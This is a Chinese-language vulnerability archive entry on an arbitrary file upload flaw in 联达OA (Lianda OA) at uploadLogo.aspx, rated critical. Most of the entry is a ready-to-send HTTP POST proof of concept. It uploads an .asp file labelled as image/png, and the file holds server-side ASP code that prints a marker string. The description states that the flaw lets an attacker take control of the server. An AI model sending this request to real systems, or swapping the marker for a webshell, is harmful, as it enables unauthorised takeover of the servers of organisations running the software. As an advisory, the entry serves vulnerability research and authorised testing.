---
title: 联达OA uploadLogo.aspx任意文件上传
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 联达OA
published: '2023-11-07'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5413.html
biupoc_url: https://poc.biu.life/ti/ukKhuhvKAA-Vo9X6Z7GGq0up2Ma1Q31xSPGKNBi5bpXVedKnLAtKZLQYbSseIiSp0OKGfjA4ZUe4EVAMXH5rAKJzkkUr
references:
- https://www.ddpoc.com/DVB-2023-5413.html
---

# 联达OA uploadLogo.aspx任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ukKhuhvKAA-Vo9X6Z7GGq0up2Ma1Q31xSPGKNBi5bpXVedKnLAtKZLQYbSseIiSp0OKGfjA4ZUe4EVAMXH5rAKJzkkUr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：联达OA
- **收录日期**：2023-11-07
- **PoC 状态**：Public

## 描述

联达动力oa是PHPOA推出的新一代OA系统,系统支持性好、安全、数据高速缓存化；支持100+应用自行安装与定义,应用表单自定义,支持应用无代码开发,支持多语言。该系统存在任意文件上传，攻击者可以上传任意文件控制服务器。

## PoC

```http
POST /Hosp_Portal/uploadLogo.aspx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 326
Content-Type: multipart/form-data; boundary=d0b7a0d40eed0e32904c8017b09eb305
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0

--d0b7a0d40eed0e32904c8017b09eb305
Content-Disposition: form-data; name="DesignId"

1
--d0b7a0d40eed0e32904c8017b09eb305
Content-Disposition: form-data; name="Filedata"; filename="{{username}}.asp"
Content-Type: image/png

<% Response.Write("pboyjnnrfipmplsukdeczudsefxmywe") %>
--d0b7a0d40eed0e32904c8017b09eb305--
```

独立文件：[`pocs/2023/2023_联达oa-uploadlogo-aspx任意文件上传.http`](../../pocs/2023/2023_联达oa-uploadlogo-aspx任意文件上传.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5413.html
